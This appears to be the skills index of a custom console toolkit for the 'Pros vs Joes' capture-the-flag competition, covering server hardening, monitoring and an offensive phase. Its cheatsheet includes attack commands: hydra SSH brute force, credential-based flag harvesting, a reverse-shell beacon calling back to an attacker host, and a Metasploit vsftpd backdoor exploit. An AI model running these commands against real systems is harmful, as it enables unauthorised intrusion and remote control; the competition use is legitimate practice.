# KuangMark11 — Skills Index

Operational skills for the Pros vs Joes CTF. Each skill covers one phase
of the competition. Read them in order for first-time setup; jump to
the relevant skill during the match.

| # | Skill | When to use |
|---|-------|-------------|
| 01 | [Pre-game Setup](01-pregame-setup.md) | 1-2 hours before the match |
| 02 | [Linux Server Lockdown](02-lockdown-linux.md) | First 15 minutes — harden every box |
| 03 | [Monitoring & Auto-Response](03-monitoring.md) | Ongoing — detect compromise and new devices |
| 04 | [Scorched Earth — Offensive](04-scorched-earth.md) | Offensive phase — attack opponent infrastructure |

## Quick console cheatsheet

```bash
# Pre-game
km11> creds default root CompetitionPW     # set initial creds for all boxes
km11> playbook pregame                     # validate toolkit
km11> run stagectf verify=True             # check kernel tarballs

# Discovery + auto-harden (uses default creds)
km11> playbook discover                    # scan + auto-fire hooks
km11> watch 3                              # live device table

# Per-device password changes
km11> creds add 10.0.0.5 root NewPW123     # store per-device override
km11> creds list                           # show default + all per-device creds

# Manual lockdown
km11> playbook first_contact 10.0.0.5      # triage → harden → canaries
km11> run linuxharden target=10.0.0.5      # harden one box
km11> run linuxharden target=10.0.0.5 verify=True  # post-reboot check

# Continuous defense
km11> playbook defend                      # scan + monitor
km11> run triage target=10.0.0.5           # evidence on alert

# Offensive (cracked creds auto-stored and reused)
km11> run credattack target=10.1.0.5 mode=hydra service=ssh pass_list=pw.txt
km11> run flagharvest target=10.1.0.5      # uses cracked creds automatically
km11> run beacon target=10.1.0.5 type=reverse_shell callback_host=10.0.X.Y
km11> run exploit target=10.1.0.5 module=exploit/unix/ftp/vsftpd_234_backdoor payload=cmd/unix/interact

# Reports + state
km11> report html report.html
km11> save
km11> ask how do I harden BIND?
```
